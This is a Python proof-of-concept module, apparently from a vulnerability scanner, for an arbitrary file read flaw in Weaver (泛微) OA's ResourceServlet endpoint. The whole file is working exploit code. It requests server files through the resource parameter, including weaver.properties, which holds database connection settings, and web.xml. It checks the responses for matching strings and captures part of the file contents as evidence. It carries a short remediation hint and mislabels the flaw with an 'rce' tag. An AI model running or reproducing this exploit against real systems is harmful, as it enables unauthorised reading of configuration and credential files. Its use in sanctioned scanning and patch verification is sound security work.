"""泛微 OA ResourceServlet 任意文件读取漏洞 POC

漏洞说明:
    泛微 OA 的 /weaver/org.springframework.web.servlet.ResourceServlet 接口
    存在任意文件读取漏洞，攻击者可通过 resource 参数读取系统任意文件。

参考:
    - eeeeeeeeee-code/POC: wpoc/泛微OA/泛微-OA系统ResourceServlet接口任意文件读取漏洞.md
"""

from modules.poc.base import BasePOC
from utils.logger import ScanResult


class WeaverResourceServletFilereadPOC(BasePOC):
    tags = ["oa", "rce", "weaver"]
    name = "泛微 OA ResourceServlet 任意文件读取"
    severity = "high"
    category = "文件读取"
    poc_id = "WeaverResourceServletFileread"

    # 目标文件及验证特征
    TARGET_FILES = [
        ("/WEB-INF/prop/weaver.properties", "DriverClasses"),
        ("/WEB-INF/web.xml", "<servlet>"),
        ("/WEB-INF/classes/init.properties", "ecology"),
    ]

    async def check(self):
        base_path = "/weaver/org.springframework.web.servlet.ResourceServlet"

        for target_file, indicator in self.TARGET_FILES:
            url = self._build_url(f"{base_path}?resource={target_file}")

            resp = await self.http.get(url)
            if not resp or resp.get("status") != 200:
                continue

            text = resp.get("text", "")

            # 验证：响应包含目标文件特征且不是 HTML 错误页
            if indicator in text and len(text) > 50 and text.strip()[:1] not in ("<", "{"):
                # 进一步排除误报：确认不是重定向或登录页
                if "login" not in text.lower() and "location.href" not in text.lower():
                    self.logger.add_result(ScanResult(
                        module="漏洞扫描",
                        name=self.name,
                        severity=self.severity,
                        target=url,
                        detail=f"泛微 OA ResourceServlet 接口存在任意文件读取漏洞，"
                               f"成功读取 {target_file}",
                        evidence=f"响应包含特征字符串 '{indicator}'，前 200 字符:\n{text[:200]}",
                        solution="升级泛微 OA 至安全版本；限制 ResourceServlet 接口访问。",
                        references=["https://github.com/eeeeeeeeee-code/POC"],
                    ))
                    return True

        return None